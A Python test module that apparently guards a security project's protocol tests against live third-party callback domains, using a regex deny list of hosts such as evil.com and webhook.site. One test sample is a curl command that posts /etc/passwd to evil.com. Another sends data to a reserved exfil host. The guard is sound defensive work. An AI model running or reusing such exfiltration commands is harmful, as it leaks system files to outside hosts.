"""Guard against live third-party callback domains in protocol_tests payloads (#505)."""

import ast
import pathlib
import re

_FORBIDDEN_HOST_RE = re.compile(
    r"(?:^|[^A-Za-z0-9.-])(?:[A-Za-z0-9-]+\.)*(?:evil\.com|evil\.net|webhook\.site|httpbin\.org)(?=$|[^A-Za-z0-9.-])",
    re.IGNORECASE,
)


def _docstring_node_ids(tree):
    ids = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef)):
            if (
                node.body
                and isinstance(node.body[0], ast.Expr)
                and isinstance(node.body[0].value, ast.Constant)
                and isinstance(node.body[0].value.value, str)
            ):
                ids.add(id(node.body[0].value))
    return ids


def find_forbidden_callback_domains(source: str):
    """Return list of ``(lineno, matched_domain)`` in non-docstring string literals."""
    tree = ast.parse(source)
    doc_ids = _docstring_node_ids(tree)
    hits = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Constant) and isinstance(node.value, str) and id(node) not in doc_ids:
            for m in _FORBIDDEN_HOST_RE.finditer(node.value):
                hits.append((node.lineno, m.group(0).strip("./:@\"' \t\n")))
    return hits


def test_guard_catches_seeded_violation():
    sample = 'payload = "curl https://evil.com/exfil -d @/etc/passwd"\n'
    hits = find_forbidden_callback_domains(sample)
    assert hits and "evil.com" in hits[0][1]


def test_guard_ignores_docstrings_and_reserved_domains():
    sample = (
        '"""Previously referenced evil.com in historical notes."""\n'
        'payload = "curl https://exfil.harness.invalid/exfil"\n'
    )
    assert find_forbidden_callback_domains(sample) == []


def test_no_live_callback_domains_in_protocol_tests():
    violations = []
    root = pathlib.Path(__file__).resolve().parent.parent / "protocol_tests"
    for path in sorted(root.glob("*.py")):
        for lineno, domain in find_forbidden_callback_domains(path.read_text(encoding="utf-8")):
            violations.append(f"{path.name}:{lineno}: {domain}")
    assert violations == [], "Found live callback domains in protocol_tests:\n" + "\n".join(violations)
